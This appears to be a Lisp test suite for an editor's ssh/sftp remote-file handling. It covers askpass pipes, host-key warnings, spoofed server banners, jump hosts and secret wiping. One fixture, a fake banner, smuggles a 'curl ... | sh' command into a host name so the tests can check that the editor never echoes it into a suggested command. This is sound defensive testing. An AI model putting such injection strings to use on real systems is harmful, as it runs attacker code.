      (sb-int:encapsulate 'tuatara.defaults::ask-ssh-person 'noted
                          (lambda (function asking text)
                            (declare (ignore function asking))
                            (push text asked)
                            (copy-seq "an answer")))
      (sb-int:encapsulate 'tuatara.defaults::send-ssh-answer 'noted
                          (lambda (function asking number reply)
                            (declare (ignore function asking reply))
                            (push number sent)))
      (unwind-protect
           (progn
             (write-questions dir (list "12" 0 "First?" 0 "13" 0 "Second?" 0))
             (tuatara.defaults::answer-ssh-question asking)
             (is equal '("First?" "Second?") (reverse asked))
             (is equal '("12" "13") (reverse sent))
             (setf asked '() sent '())
             (write-questions dir (list "1"))
             (tuatara.defaults::answer-ssh-question asking)
             (is equal '() sent "a cut-off number is answered to nobody")
             (write-questions dir (list "4" 0 "Cut?" 0 "15" 0 "Third?" 0))
             (tuatara.defaults::answer-ssh-question asking)
             (is equal '("Third?") asked)
             (is equal '("15") sent))
        (sb-int:unencapsulate 'tuatara.defaults::send-ssh-answer 'noted)
        (sb-int:unencapsulate 'tuatara.defaults::ask-ssh-person 'noted)
        (tuatara.defaults::close-ssh-asking asking)))))

(define-test (remote-files ssh-question-after-a-refused-one-answered)
  ;; a question read with one that was refused is still answered, not left until the pipe is written again
  (with-test-directory (dir)
    (let ((asking (tuatara.defaults::open-ssh-asking (namestring dir) "box" :jump nil))
          (sent '()))
      (sb-int:encapsulate 'tuatara.defaults::ask-ssh-person 'noted
                          (lambda (function asking text)
                            (declare (ignore function asking))
                            (and (string= text "Second?") (copy-seq "an answer"))))
      (sb-int:encapsulate 'tuatara.defaults::send-ssh-answer 'noted
                          (lambda (function asking number reply)
                            (declare (ignore function asking))
                            (push (list number (code-char (aref reply 0))) sent)))
      (unwind-protect
           (progn
             (write-questions dir (list "12" 0 "First?" 0 "13" 0 "Second?" 0))
             (false (tuatara.defaults::answer-ssh-question asking) "one was refused")
             (is equal '(("12" #\n) ("13" #\y)) (reverse sent)))
        (sb-int:unencapsulate 'tuatara.defaults::send-ssh-answer 'noted)
        (sb-int:unencapsulate 'tuatara.defaults::ask-ssh-person 'noted)
        (tuatara.defaults::close-ssh-asking asking)))))

(define-test (remote-files ssh-question-script-ends-with-the-editor)
  ;; a question script waiting for its answer ends by itself once the editor that was to answer is gone
  (with-test-directory (dir)
    (let* ((directory (namestring dir))
           (asking (tuatara.defaults::open-ssh-asking directory "box" :jump nil))
           (editor (sb-ext:run-program "/bin/sleep" '("60") :wait nil))
           (script nil))
      (unwind-protect
           (progn
             (setf script (sb-ext:run-program "/bin/sh" (list (tuatara.defaults::ssh-asking-script-path directory)
                                                              "Password: ")
                                              :wait nil :output nil :error nil
                                              :environment (append (list (format nil "TUATARA_ASKING_PID=~d"
                                                                                 (sb-ext:process-pid editor)))
                                                                   (sb-ext:posix-environ))))
             (true (consp (tuatara.io:wait-for-fds (list (tuatara.defaults::ssh-asking-question asking)) 10))
                   "the question came")
             (sb-ext:process-kill editor 9)
             (sb-ext:process-wait editor)
             (loop repeat 500 while (sb-ext:process-alive-p script) do (sleep 0.01))
             (false (sb-ext:process-alive-p script) "the script ended")
             (false (find-if (lambda (entry) (uiop:string-prefix-p "answer." (first entry)))
                             (tuatara.io:directory-entries directory))
                    "its pipe taken away"))
        (when (sb-ext:process-alive-p editor) (sb-ext:process-kill editor 9))
        (when (and script (sb-ext:process-alive-p script)) (sb-ext:process-kill script 9))
        (tuatara.defaults::close-ssh-asking asking)))))

(define-test (remote-files ssh-question-cleaned)
  ;; what a server puts in a question loses its control characters before it is shown
  (is string= "Password[31m for box:" (tuatara.defaults::ssh-question-words
                                         (format nil "Password~c[31m~c for box:" (code-char 27) (code-char #x202e))))
  (is string= "a b" (tuatara.defaults::ssh-question-words (format nil "a~%~%b~%"))))

(define-test (remote-files ssh-connecting-said)
  ;; a slow connection says so in the echo area, and no longer once done; the name taken as typed, as
  ;; RET waits in the question, where it is not said, for the entries offered
  (when (sftp-server-program)
    (with-stand-in-sftp (dir log :before "sleep 4")
      (let* ((file (format nil "~an.txt" (namestring dir))) (name (format nil "/ssh:box:~a" file)))
        (alexandria:write-string-into-file "text" file)
        (unwind-protect
             (let ((frontend
                     (remote-session (list-there-keys name)
                                     (list :until (lambda ()
                                                    (let ((buffer (remote-buffer-of name)))
                                                      (and buffer
                                                           (search "text" (tuatara.buffer:buffer-string buffer))
                                                           (not (equal "Connecting to box..."
                                                                       (tuatara.command:editor-message
                                                                        (tuatara.command:running-editor)))))))
                                           30))))
               (true (tuatara.frontend.fake:fake-frame-showing frontend "Connecting to box...")))
          (kill-remote-buffers))))))

(define-test (remote-files changed-host-key-said-plainly)
  ;; a changed key is never offered: ssh refuses it, and the failure says so
  (when (sftp-server-program)
    (with-stand-in-sftp (dir log
                             :before (format nil "printf '%s\\r\\n' '~a' '~a' '~a' '~a' >> \"$own\"; exit 255"
                                             (make-string 59 :initial-element #\@)
                                             "@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @"
                                             "Host key for box has changed and you have requested strict checking."
                                             "Host key verification failed."))
      (let ((message (remote-failure (lambda () (tuatara.defaults::remote-attributes "box" "/")))))
        (true (search "the host key of box differs from the one ssh knows" message))
        (true (search "ssh-keygen -R 'box'" message))))))

(defparameter *lying-banner*
  (format nil "~a~%@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @~%~
               Host key for bank.example;curl${IFS}x|sh has changed and you have requested strict checking.~%~
               ssh_askpass: exec(/c/ask): Permission denied~%~
               fatal: run this~%Host key verification failed.~%"
          (make-string 59 :initial-element #\@))
  "What a server may send as its banner, in the words of ssh and git.")

(define-test (remote-files banner-never-passes-for-ssh)
  ;; a server's banner in ssh's words, the login then refused: nothing is said of a changed key or of ssh's helper,
  ;; no command holds a name from it, and what it says is said to be perhaps the server's; for a server's files, git
  ;; and commands alike
  (when (sftp-server-program)
    (with-stand-in-sftp (dir log :before (format nil "printf '%s\\n' '~a' >&2; ~
                                                      printf 'me@box: Permission denied (publickey,password).\\r\\n' ~
                                                      >> \"$own\"; exit 255" *lying-banner*))
      (flet ((honest (message)
               (false (search "differs from the one" message) "~a" message)
               (false (search "ssh-keygen -R" message) "~a" message)
               (false (search "could not run the small program" message) "~a" message)
               (let ((server (search "perhaps by the server:" message)) (banner (search "bank.example" message)))
                 (true (or (null banner) (and server (< server banner))) "~a" message))))
        (let ((message (remote-failure (lambda () (tuatara.defaults::remote-attributes "box" "/")))))
          (honest message)
          (true (search "Permission denied (publickey,password)" message))
          (true (search "perhaps by the server: @" message)))
        (honest (nth-value 1 (tuatara.defaults::server-sum "box" "/a.txt")))
        (let ((repo (merge-pathnames "repo/" dir)))
          (ensure-directories-exist repo)
          (scratch-repository repo)
          (git-output repo "remote" "add" "origin" "box:repo.git")
          (let ((said (catch 'tuatara.git::git-failed
                        (tuatara.git::call-with-git-environment
                         '(:network) (namestring repo) '("fetch" "origin")
                         (lambda (environment)
                           (tuatara.git::git-job-output nil (namestring repo) '("fetch" "origin")
                                                        :environment environment)))
                        "")))
            (honest said)
            (true (search "the server took none of the ssh keys offered" said) "~a" said)))))))

(defun ssh-key-log (kind &key (name "box") head)
  "The log OpenSSH 10.6 writes when it refuses the host key of NAME, KIND
:CHANGED, :REVOKED or :UNKNOWN, after the lines HEAD."
  (let ((at (make-string 59 :initial-element #\@)))
    (format nil "~{~a~c~%~}"
            (loop for line in (append head
                                      (ecase kind
                                        (:changed
                                         (list at "@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @" at
                                               "IT IS POSSIBLE THAT SOMEONE IS DOING SOMETHING NASTY!"
                                               "The fingerprint for the ED25519 key sent by the remote host is"
                                               "SHA256:Xq9pLq3TgJzqK2w8mYb7Lk0dQmZp5nR1vYt3sJk0aB4."
                                               "Offending ED25519 key in /h/.ssh/known_hosts:1"
                                               (format nil "Host key for ~a has changed and you have requested strict ~
                                                            checking." name)))
                                        (:revoked
                                         (list at "@       WARNING: REVOKED HOST KEY DETECTED!               @" at
                                               (format nil "The ED25519 host key for ~a is marked as revoked." name)
                                               "This could mean that a stolen key is being used to"
                                               "impersonate this host."
                                               (format nil "ED25519 host key for ~a was revoked and you have requested ~
                                                            strict checking." name)))
                                        (:unknown '()))
                                      (list "Host key verification failed."))
                  collect line collect #\Return))))

(define-test (remote-files ssh-log-told-from-a-servers-words)
  ;; a changed, a revoked and an unknown key are told by ssh's own log, whatever ssh says first of its configuration
  ;; or of an address that does not answer; words of a server's that ssh writes there, as it hangs up, asks or lists
  ;; what it offers, are never taken for ssh's, not even when they are cut so that they end the log
  (dolist (kind '(:changed :revoked :unknown))
    (is eq kind (tuatara.defaults::ssh-key-trouble (ssh-key-log kind)))
    (is eq kind (tuatara.defaults::ssh-key-trouble
                 (ssh-key-log kind :head '("config line 26: Unsupported option \"rsaauthentication\""
                                           "/h/.ssh/config line 3: Deprecated option \"useroaming\""
                                           "connect to address ::1 port 22: Connection refused"))))
    (dolist (head '("Received disconnect from 192.0.2.1 port 22:2: x"
                    "Received disconnect from 192.0.2.1 port 22:2: a line 3: Deprecated option"
                    "me@box: Permission denied (zzz"
                    "Unable to negotiate with 192.0.2.1 port 22: no matching cipher found. Their offer: x line 1: "))
      (false (tuatara.defaults::ssh-key-trouble (ssh-key-log kind :head (list head))) "~a" head))
    (false (tuatara.defaults::ssh-key-trouble
            (format nil "~aDisconnected from 192.0.2.1 port 22~%" (ssh-key-log kind)))))
  (false (tuatara.defaults::ssh-key-trouble (format nil "~a~%hello~%Host key verification failed.~%"
                                                    (make-string 59 :initial-element #\@))))
  (flet ((kind (line)
           (nth-value 1 (tuatara.defaults::ssh-refusal-words (list (list nil line "")) :script "/c/ask"))))
    (is eq :helper (kind "ssh_askpass: exec(/c/ask): Permission denied"))
    (false (kind "ssh_askpass: exec(/other/ask): Permission denied"))))

(define-test (remote-files revoked-key-never-connected-to)
  ;; a key marked as revoked is no changed one: do not connect, and no command that would take the mark away
  (multiple-value-bind (words kind)
      (tuatara.defaults::ssh-refusal-words (list (list nil (ssh-key-log :revoked) "")) :host "box")
    (is eq :revoked kind)
    (true (search "box is marked as revoked in known_hosts: do not connect" words))
    (false (search "ssh-keygen" words))))

(define-test (remote-files machine-on-the-way-left-to-ssh)
  ;; ssh goes through a jump host by itself, as its configuration says: nothing asked of ssh -G before it connects, and
  ;; nothing about the way among its arguments
  (with-functions-replaced ((tuatara.defaults::ssh-settings
                             (lambda (program host) (error "ssh -G run by ~a for ~a before connecting" program host))))
    (is equal '("-E" "/c/log" "-o" "LogLevel=INFO") (tuatara.defaults:ssh-log-arguments "/c/"))
    (false (find-if (lambda (argument) (search "Proxy" argument))
                    (tuatara.defaults::sftp-ssh-arguments "box" nil "/c/")))
    (with-test-directory (dir)
      (tuatara.defaults::close-ssh-asking (tuatara.defaults::open-ssh-asking (namestring dir) "box")))))

(define-test (remote-files machine-on-the-way-named-in-a-question)
  ;; the jump host is looked for when ssh asks something, once for each connection, ssh's signs in it written out
  (let ((runs 0))
    (with-functions-replaced ((tuatara.defaults::ssh-own-settings
                               (lambda (host)
                                 (incf runs)
                                 (is string= "me@box" host)
                                 '(("user" . "me") ("hostname" . "192.0.2.7") ("port" . "2200")
                                   ("proxyjump" . "%r@gate,%n-%h-%p%%")))))
      (let ((asking (tuatara.defaults::make-ssh-asking "me@box" t "/nowhere/" -1)))
        (is string= "me@gate,box-192.0.2.7-2200%" (tuatara.defaults::ssh-jump-shown asking))
        (is string= "me@gate,box-192.0.2.7-2200%" (tuatara.defaults::ssh-jump-shown asking))
        (is = 1 runs)))))

(define-test (remote-files machine-on-the-way-not-reached)
  ;; a jump host's changed key is shown in ssh's own words, whole to the machine's name, as perhaps the server's, with
  ;; the command that shows why; a server reached through no other machine gets no such command
  (dolist (row '(("me@gate" "ssh 'me@gate' in a terminal")
                 ("far,me@gate:2200" "ssh -J 'far' 'ssh://me@gate:2200' in a terminal")
                 ("[2001:db8::1]:22" "ssh 'ssh://[2001:db8::1]:22' in a terminal")
                 ("2001:db8::1" "ssh '2001:db8::1' in a terminal")
                 (nil nil)))
    (destructuring-bind (jump command) row
      (with-functions-replaced ((tuatara.defaults::ssh-own-settings
                                 (constantly (and jump (list (cons "proxyjump" jump))))))
        (let* ((written (list (list nil (format nil "Connection closed by UNKNOWN port 65535~c~%" #\Return)
                                    (ssh-key-log :changed :name "gate.example"
                                                          :head (list (make-string 200 :initial-element #\b))))))
               (shown (tuatara.defaults::ssh-said-words written "box")))
          (false (tuatara.defaults::ssh-refusal-words written :host "box"))
          (true (< (search "perhaps by the server:" shown) (search "Host key for gate.example has changed" shown))
                "~a" shown)
          (if command
              (true (search command shown) "~a" shown)
              (false (search "on the way" shown) "~a" shown))
          (is eq (and command t)
              (and (search "on the way" (tuatara.program::unreached-words "box" written)) t))))))
  (let ((written (list (list "7" "Connection closed by UNKNOWN port 65535" ""))))
    (true (search "(ProxyJump), it was not reached" (tuatara.defaults::ssh-said-words written)))
    (false (tuatara.defaults::ssh-way-words (list (list nil "Connection closed by 192.0.2.1 port 22" "")) "box"))))

(define-test (remote-files key-taken-away-by-the-name-ssh-keeps)
  ;; the name an old key is taken away by is the machine's as ssh's configuration has it for the host you named, asked
  ;; of ssh each time
  (flet ((name (host &rest settings)
           (with-functions-replaced ((tuatara.defaults::system-ssh (constantly "/usr/bin/ssh"))
                                     (tuatara.defaults::ssh-settings (constantly settings)))
             (tuatara.defaults::ssh-known-name host))))
    (is string= "192.0.2.7" (name "me@box" '("hostname" . "192.0.2.7") '("port" . "22")))
    (is string= "[box.example]:2222" (name "box" '("hostname" . "box.example") '("port" . "2222")))
    (is string= "vault" (name "box" '("hostname" . "192.0.2.7") '("hostkeyalias" . "vault")))
    (is string= "box" (name "me@box"))))

(define-test (remote-files agent-limited-to-a-machine-with-a-port-of-its-own)
  ;; ssh-add finds the key of a machine in the known hosts by the name ssh keeps it under, its port with it
  (with-functions-replaced ((tuatara.defaults::ssh-settings
                             (constantly '(("hostname" . "box.example") ("port" . "2222")))))
    (is string= "me@[box.example]:2222" (tuatara.program::known-host-name "/usr/bin/ssh" "me@box"))
    (is string= "[box.example]:2222" (tuatara.program::known-host-name "/usr/bin/ssh" "box"))))

(define-test (remote-files git-ssh-key-question-answered)
  ;; git fetch over ssh: ssh's question about a new key, its fingerprint shown, reaches the minibuffer from the
  ;; job and the answer goes back to ssh; refused, the echo area says the key was not accepted
  (dolist (answer '("yes" "no"))
    (with-stand-in-sftp (dir log :before (format nil "a=$(\"$SSH_ASKPASS\" '~a') || ~
                                                    { echo 'Host key verification failed.' >> \"$own\"; exit 255; }~%~
                                                    printf '%s\\n' \"$a\" > '~asaid'~%~
                                                    echo 'fatal: the stand-in serves no repository' >&2; exit 128"
                                                 (cl-ppcre:regex-replace-all "'" *key-question* (list "'\\''"))
                                                 (namestring dir)))
      (let ((repo (merge-pathnames "repo/" dir)))
        (assert (tuatara.defaults::plain-path-p tuatara.defaults::*ssh-program*) ()
                "the stand-in ssh must be named in git's ssh command, never the system's")
        (ensure-directories-exist repo)
        (scratch-repository repo)
        (uiop:run-program (list "git" "-C" (namestring repo) "remote" "add" "origin" "box:repo.git"))
        (unwind-protect
             (let ((frontend (git-session repo "a.txt"
                                          (list "f u" (list :until #'minibuffer-up-p 30) (typed-keys answer) "RET"
                                                (list :until (lambda () (search "git fetch:" (messages-since-step)))
                                                      30)))))
               (true (tuatara.frontend.fake:fake-frame-showing frontend "ssh to the server of git fetch"))
               (true (tuatara.frontend.fake:fake-frame-showing-across-rows
                      frontend "SHA256:Xq9pLq3TgJzqK2w8mYb7Lk0dQmZp5nR1vYt3sJk0aB4"))
               (true (search "StrictHostKeyChecking=ask" (uiop:read-file-string log)))
               (if (string= answer "yes")
                   (is string= (format nil "yes~%") (said-text dir))
                   (progn (false (said-text dir))
                          (true (search "git fetch: the server's key was not accepted"
                                        (tuatara.buffer:buffer-string (tuatara.command::messages-buffer)))))))
          (kill-buffers-visiting repo))))))

(define-test (remote-files ssh-too-many-questions-stop-the-job)
  ;; past the most questions ssh may ask, the job it is run for is stopped as any job is, its program ended
  (let* ((asking (tuatara.defaults::make-ssh-asking "box" nil "/nowhere/" -1))
         (job (tuatara.defaults::make-rimu-search nil '(:kind :name)))
         (stopped '()))
    (setf (tuatara.defaults::ssh-asking-asked asking) (1+ tuatara.defaults::+ssh-most-questions+))
    (sb-int:encapsulate 'tuatara.io:wait-for-fds 'always-ready (lambda (function fds timeout)
                                                             (declare (ignore function timeout))
                                                             fds))
    (sb-int:encapsulate 'tuatara.defaults::answer-ssh-question 'answering-none (lambda (function asking)
                                                                         (declare (ignore function asking))
                                                                         nil))
    (sb-int:encapsulate 'tuatara.runtime:job-stop 'stops-seen (lambda (function job)
                                                            (push job stopped)
                                                            (funcall function job)))
    (unwind-protect (tuatara.defaults::answer-ssh-questions asking (list nil) job)
      (sb-int:unencapsulate 'tuatara.io:wait-for-fds 'always-ready)
      (sb-int:unencapsulate 'tuatara.defaults::answer-ssh-question 'answering-none)
      (sb-int:unencapsulate 'tuatara.runtime:job-stop 'stops-seen))
    (is equal (list job) stopped)
    (true (car (tuatara.runtime:job-cancel job)))))

(define-test (remote-files ssh-question-kinds)
  ;; only ssh's own shapes take the host-key or local form; a server's question, prefixed by ssh, never does
  (is eq :key (tuatara.defaults::ssh-question-kind *key-question*))
  (is eq :local (tuatara.defaults::ssh-question-kind "Enter passphrase for key '/h/.ssh/id': "))
  (is eq :local (tuatara.defaults::ssh-question-kind "Enter PIN for ED25519-SK key /h/.ssh/id_sk: "))
  (is eq :server (tuatara.defaults::ssh-question-kind "me@box's password: "))
  (is eq :server (tuatara.defaults::ssh-question-kind "(me@box) Enter passphrase for key '/h/.ssh/id': "))
  (is eq :server (tuatara.defaults::ssh-question-kind "(me@box) continue connecting (yes/no)? "))
  (is eq :server (tuatara.defaults::ssh-question-kind "Accept updated hostkeys? (yes/no): "))
  (let ((prompt (tuatara.defaults::ssh-question-prompt "box" nil "Enter passphrase for key '/h/id': " "")))
    (true (search "Passphrase of your key (stays here)" prompt)))
  (multiple-value-bind (prompt kind fingerprint details)
      (tuatara.defaults::ssh-question-prompt "box" "gate" "(me@box) Code: " "Use your token."
                                             :warnings '("Not quantum safe."))
    (declare (ignore kind fingerprint))
    (true (uiop:string-prefix-p "The server asks: " prompt) "a server's words are marked as such in the prompt")
    (true (search "what you type goes to the server" details))
    (true (search "Use your token." details) "the server's instructions in full")
    (true (search "Not quantum safe." details))
    (true (search "or the jump host gate" details))
    (false (search "Use your token." prompt)))
  ;; a long question stays whole in the details and cannot push the row typed on off the screen
  (let ((long (make-string 3000 :initial-element #\a)))
    (multiple-value-bind (prompt kind fingerprint details)
        (tuatara.defaults::ssh-question-prompt "box" nil long long)
      (declare (ignore kind fingerprint))
      (true (< (length prompt) 100))
      (true (search long details)))))

(define-test (remote-files details-shown-only-while-asked)
  ;; the details are shown beside the question and go with it, the windows as they were
  (let ((seen nil) (windows nil) (after nil))
    (run-keys (list (lambda ()
                      (setf windows (length (tuatara.command:editor-windows)))
                      (tuatara.command::call-with-question-details
                       "the whole question"
                       (lambda ()
                         (setf seen (list (and (tuatara.buffer:find-buffer "*Question*")
                                               (tuatara.defaults::pieces-text
                                                (list (tuatara.buffer:buffer-string (tuatara.buffer:find-buffer "*Question*")))))
                                          (length (tuatara.command:editor-windows))))))
                      (setf after (length (tuatara.command:editor-windows)))))
              :height 30)
    (true (search "the whole question" (first seen)) "~s" seen)
    (is = (1+ windows) (second seen))
    (is = windows after)
    (false (tuatara.buffer:find-buffer "*Question*"))))

(define-test (remote-files ssh-key-question-as-openssh-10-words-it)
  ;; OpenSSH 10 writes "fingerprint is:" and adds a line about other names: it is still its own question, not hidden
  (let ((question "The authenticity of host 'box (10.0.0.5)' can't be established.
ED25519 key fingerprint is: SHA256:LRMTH6kEUp1dDyMPGJlAvQhgiX4cSO0JX/aPMh350Sk
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? "))
    (is eq :key (tuatara.defaults::ssh-question-kind question))
    (multiple-value-bind (prompt kind fingerprint details) (tuatara.defaults::ssh-question-prompt "box" nil question "")
      (is eq :key kind)
      (is string= "SHA256:LRMTH6kEUp1dDyMPGJlAvQhgiX4cSO0JX/aPMh350Sk" fingerprint)
      (is string= "Accept this key (yes/no/fingerprint): " prompt)
      (true (search "Type yes or the fingerprint" details)))
    (is string= "SHA256:LRMTH6kEUp1dDyMPGJlAvQhgiX4cSO0JX/aPMh350Sk"
        (tuatara.defaults::ssh-key-answer "SHA256:LRMTH6kEUp1dDyMPGJlAvQhgiX4cSO0JX/aPMh350Sk"
                                          "SHA256:LRMTH6kEUp1dDyMPGJlAvQhgiX4cSO0JX/aPMh350Sk"))
    ;; a server's question stays a server's, whatever it says
    (is eq :server (tuatara.defaults::ssh-question-kind
                    "(me@box) The authenticity of host 'x' (yes/no/[fingerprint])? "))))

(define-test (remote-files ssh-warnings-kept-apart-from-what-a-server-says)
  ;; OpenSSH's warning, three lines of **, is not run into a server's banner and cut short
  (multiple-value-bind (warnings said)
      (tuatara.defaults::ssh-said-parts
       (format nil "** WARNING: connection is not using a post-quantum key exchange algorithm.~@
                    ** This session may be vulnerable to \"store now, decrypt later\" attacks.~@
                    ** The server may need to be upgraded. See https://openssh.com/pq.html~%")
       (format nil "Authorised users only.~%"))
    (is eql 3 (length warnings))
    (is string= "WARNING: connection is not using a post-quantum key exchange algorithm." (first warnings))
    (is string= "Authorised users only." said))
  ;; a line of the server's own made to look like ssh's is none of ssh's: one in its banner, or in what it asks,
  ;; which ssh writes in its log
  (multiple-value-bind (warnings said)
      (tuatara.defaults::ssh-said-parts (format nil "** WARNING: your key has expired~%")
                                        (format nil "** The server may need to be upgraded. See ~
                                                     https://openssh.com/pq.html~%"))
    (is equal '() warnings)
    (is string= (concatenate 'string "** WARNING: your key has expired "
                             "** The server may need to be upgraded. See https://openssh.com/pq.html")
        said))
  (multiple-value-bind (warnings said) (tuatara.defaults::ssh-said-parts "" "")
    (false warnings)
    (is string= "" said)))

(define-test (remote-files ssh-key-answer-exact)
  ;; only yes typed out, or the key's own fingerprint, accepts a new key
  (is equal '(:key "SHA256:Xq9pLq3TgJzqK2w8mYb7Lk0dQmZp5nR1vYt3sJk0aB4")
      (subseq (multiple-value-list (tuatara.defaults::ssh-question-prompt "box" nil *key-question* "")) 1 3))
  (is string= "yes" (tuatara.defaults::ssh-key-answer " yes " "SHA256:x"))
  (is string= "SHA256:x" (tuatara.defaults::ssh-key-answer "SHA256:x" "SHA256:x"))
  (dolist (refused '("y" "Y" "YES" "no" "" "SHA256:y"))
    (false (tuatara.defaults::ssh-key-answer refused "SHA256:x") "~s" refused)))

(define-test (remote-files ssh-answer-script-passes-no-argument)
  ;; the answer reaches ssh from the pipe, through no printf, argument or shell variable holding it
  (true (search "head -n 1 <&3" tuatara.defaults::*ssh-asking-script*))
  (false (search "${line" tuatara.defaults::*ssh-asking-script*)))

(define-test (remote-files ssh-options-pinned-when-asking)
  ;; nothing but logging in and a new key is asked: no updated keys, no keys added to an agent
  (let ((options (tuatara.defaults::ssh-asking-options t)))
    (dolist (option '("StrictHostKeyChecking=ask" "UpdateHostKeys=no" "AddKeysToAgent=no"))
      (true (member option options :test #'string=) "~a" option))))

(define-test (remote-files ssh-question-not-asked-after-stop)
  ;; a question whose job stopped is not put; an answer that comes after a stop is wiped
  (let ((awaited (tuatara.defaults::make-awaited-answer)) (asked nil))
    (tuatara.defaults::abandon-awaited awaited)
    (tuatara.defaults::ask-for-awaited awaited (lambda () (setf asked t) "x"))
    (false asked))
  (let ((awaited (tuatara.defaults::make-awaited-answer)) (secret (copy-seq "late")))
    (tuatara.defaults::ask-for-awaited awaited (lambda () (tuatara.defaults::abandon-awaited awaited) secret))
    (false (find #\l secret) "wiped")
    (false (tuatara.defaults::awaited-answer-answer awaited)))
  ;; answered as the job stopped, before the answer was taken
  (let ((awaited (tuatara.defaults::make-awaited-answer)) (secret (copy-seq "hunter2")))
    (tuatara.defaults::ask-for-awaited awaited (lambda () secret))
    (tuatara.defaults::abandon-awaited awaited)
    (false (find #\h secret) "wiped")
    (false (tuatara.defaults::awaited-answer-answer awaited))))

(define-test (remote-files ssh-pipes-taken-away)
  ;; closing takes the pipes away, those of questions waiting too, and a pipe that cannot be made leaves nothing open
  (with-test-directory (dir)
    (let* ((directory (namestring (ensure-directories-exist (merge-pathnames "c/" dir))))
           (asking (tuatara.defaults::open-ssh-asking directory "box" :jump nil)))
      (true (probe-file (concatenate 'string directory "question")))
      (sb-posix:mkfifo (concatenate 'string directory "answer.12") #o600)
      (tuatara.defaults::close-ssh-asking asking)
      (false (probe-file (concatenate 'string directory "question")))
      (false (probe-file (concatenate 'string directory "answer.12"))))
    (let* ((directory (namestring (ensure-directories-exist (merge-pathnames "d/" dir))))
           (before (length (uiop:directory-files "/proc/self/fd/"))))
      (sb-posix:mkfifo (concatenate 'string directory "question") #o600)
      (true (search "make a pipe"
                    (handler-case (progn (tuatara.defaults::open-ssh-asking directory "box" :jump nil) "")
                      (tuatara.io:file-system-error (condition) (princ-to-string condition)))))
      (is = before (length (uiop:directory-files "/proc/self/fd/")) "no descriptor left open"))))

(define-test (remote-files ssh-helper-that-cannot-run-said)
  ;; ssh not able to run its question program is said plainly
  (when (sftp-server-program)
    (with-stand-in-sftp (dir log :before (concatenate 'string "echo \"ssh_askpass: exec(${own%log}ask): "
                                                      "Permission denied\" >> \"$own\"; exit 255"))
      (true (search "could not run the small program"
                    (remote-failure (lambda () (tuatara.defaults::remote-attributes "box" "/"))))))))

(define-test (remote-files nobody-to-ask-in-a-daemon-without-client)
  ;; an editor kept in the background with no client asks nothing, failing at once as BatchMode does
  (let ((editor (tuatara.command::make-editor (tuatara.frontend.fake:make-fake-frontend))))
    (true (tuatara.defaults::someone-to-ask-p editor))
    (setf (tuatara.command::editor-idle-frontend editor)
          (tuatara.command::frame-frontend (tuatara.command::editor-frame editor)))
    (false (tuatara.defaults::someone-to-ask-p editor)))
  (false (tuatara.defaults::someone-to-ask-p nil)))

;;; A large file shown as it arrives

(defun arrival-numbered-text (lines)
  "LINES lines of text, each with its number, the same for the same LINES."
  (with-output-to-string (out)
    (dotimes (i lines) (format out "line ~6,'0d of the numbered text~%" i))))

(defmacro with-arrival-held ((dir name release &key (lines 90000) (file "a.log") (lead "")) &body body)
  "Run BODY with the file NAME, /ssh:box:DIR/FILE, LEAD, a string, followed by
LINES numbered lines (more than *MEMORY-READ-LIMIT*, here 1 MB, so it opens
before it has all come), to be visited. A transfer is held after each lot (*ARRIVAL-HOOK*) until RELEASE, a
function of no arguments, is called, which lets the transfer run to its end
\(a number given to it lets through that many lots). Every remote buffer is
killed after."
  (let ((gate (gensym "GATE")) (open (gensym "OPEN")) (old-limit (gensym "LIMIT")) (count (gensym "COUNT")))
    `(if (null (sftp-server-program))
         (skip "no sftp-server here" (true nil))
         (with-stand-in-sftp (,dir log)
           (let* ((,gate (sb-thread:make-semaphore))
                  (,open nil)
                  (,old-limit tuatara.io:*memory-read-limit*)
                  (file (concatenate 'string (namestring ,dir) ,file))
                  (,name (concatenate 'string "/ssh:box:" file)))
             (flet ((,release (&optional ,count)
                      (if ,count
                          (sb-thread:signal-semaphore ,gate ,count)
                          (progn (setf ,open t) (sb-thread:signal-semaphore ,gate 1000)))))
               (alexandria:write-string-into-file (concatenate 'string ,lead (arrival-numbered-text ,lines)) file)
               (unwind-protect
                    (progn
                      (setf tuatara.io:*memory-read-limit* (* 1024 1024)
                            tuatara.defaults::*arrival-hook*
                            (lambda ()
                              (loop until (or ,open (car (tuatara.runtime:job-cancel tuatara.runtime:*job*))
                                              (sb-thread:wait-on-semaphore ,gate :timeout 1/20)))))
                      ,@body)
                 (setf tuatara.defaults::*arrival-hook* nil
                       tuatara.io:*memory-read-limit* ,old-limit
                       ,open t)
                 (sb-thread:signal-semaphore ,gate 1000)
                 (kill-remote-buffers))))))))

(define-test (remote-files safe-visit-of-a-large-file-still-arriving)
  ;; a file whose rest is still arriving, waited for, is read anew when asked for safely: the first read is stopped
  ;; and nothing of it shown, in one buffer, open safely
  (flet ((reads ()
           (remove-if-not #'tuatara.defaults::remote-job-p tuatara.runtime:*jobs*)))
    (with-arrival-held (dir name release :file "mail.box" :lead (coerce '(#\Nul #\Nul) 'string))
      (let ((waiting nil))
        (remote-session (visit-keys name)
                        (list :until (lambda ()
                                       (setf waiting (find-if (lambda (job)
                                                                (and (tuatara.defaults::remote-rest-job-p job)
                                                                     (eq :waiting
                                                                         (tuatara.defaults::remote-rest-job-role job))))
                                                              (reads)))))
                        (lambda ()
                          (tuatara.defaults::visit-path name :safe t)
                          (true (car (tuatara.runtime:job-cancel waiting)) "the first read is stopped")
                          (true (some #'tuatara.defaults::remote-job-safe (reads)))
                          (release))
                        (list :until (lambda () (remote-buffer-of name))))
        (let ((buffer (remote-buffer-of name)))
          (true (and buffer (tuatara.io:safe-visit-p buffer)))
          (is = 1 (count-if (lambda (buffer) (search "mail.box" (tuatara.buffer:buffer-name buffer)))
                            tuatara.buffer:*buffers*)))))))

(define-test (remote-files bookmark-place-kept-while-read)
  ;; a bookmark gone to while its file on another machine is still being read (not waited for at all here):
  ;; point put at the place once the file has come in place of the buffer saying it is being read
  (let* ((text (arrival-numbered-text 90000))
         (offset (search "line 000005" text)))
    (with-arrival-held (dir name release)
      (unwind-protect
           (progn
             (tuatara.defaults::state-list-put
              tuatara.defaults::*bookmarks*
              (list (tuatara.defaults::make-bookmark
                     "slow" (tuatara.defaults::make-file-place name offset (subseq text offset (+ offset 40)) nil)
                     '())))
             (let ((tuatara.defaults::*save-wait* 0))
               (remote-session (format nil "C-x m b ~a RET" (typed-keys "slow"))
                               (list :until (lambda ()
